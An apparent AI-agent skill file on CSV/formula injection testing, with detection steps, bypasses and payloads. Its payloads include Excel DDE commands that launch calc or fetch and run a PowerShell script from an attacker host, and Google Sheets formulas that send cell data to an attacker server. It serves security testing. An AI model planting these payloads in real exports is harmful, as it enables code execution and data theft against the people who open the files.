---
name: csv-injection
description: "CSV / formula injection testing. Use when user input lands in an exported CSV/XLSX (reports, invoices, user lists) that a victim opens in Excel/Sheets."
metadata:
  user-invocable: "true"
---

# CSV Injection (Formula Injection)

## Shortcut
Put a formula in any field that gets exported (name, address, note). Start the value with `=`, `+`, `-`, `@` (or tab/CR before `=`). In Excel, DDE (`=cmd|'/C calc'!A0`) runs commands on open; in Google Sheets, `=IMPORTXML(...)` exfiltrates data to your server. Download the export and confirm the cell is a live formula.

## Detection
- Submit `=1+1` in an exported field; open the CSV — if the cell shows `2`, formulas execute.
- Submit `=HYPERLINK("//attacker/?x","click")` or a Sheets `IMPORT*` and watch for a callback.
- False positives: apps that prefix cells with `'` or escape leading `=`/`+`/`-`/`@` are protected. Verify the raw exported byte is the formula char, not quoted.

## Payloads
Excel DDE / command exec (victim must allow the prompts):
```
=cmd|'/C calc'!A0
=cmd|'/C powershell IEX(wget attacker/shell.ps1)'!A0
@SUM(1+1)*cmd|'/C calc'!A0
=rundll32|'URL.dll,OpenURL calc.exe'!A
```
Google Sheets remote fetch / blind exfil:
```
=IMPORTXML("http://attacker/?d="&CONCATENATE(A1:A50),"//a")
=IMPORTDATA("http://attacker/?leak")
=IMAGE("http://attacker/?"&A1)
```
Filter-bypass obfuscation (null/whitespace between letters, prefix math):
```
=AAAA+BBBB-CCCC&cmd|'/c calc.exe'!A
```

## Bypasses
- Leading-char filter: prefix with a neutral char that the sheet still evaluates (e.g. `=` after a tab `0x09`, or CR).
- Quote-escape only on `=`: try `+`, `-`, `@` starters.

## Escalation & Impact
- Excel DDE -> RCE on the analyst's machine who opens the report (phishing-grade, needs their click-through).
- Sheets/HYPERLINK -> data exfiltration of other cells (adjacent sensitive data) and credential phishing.
- Report with a benign PoC (`=IMPORTXML` callback or `=1+1`); don't ship real malware.

## Tools
- A listener (`python3 -m http.server`) / Collaborator to catch IMPORT/IMAGE callbacks.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSV%20Injection
- https://owasp.org/www-community/attacks/CSV_Injection
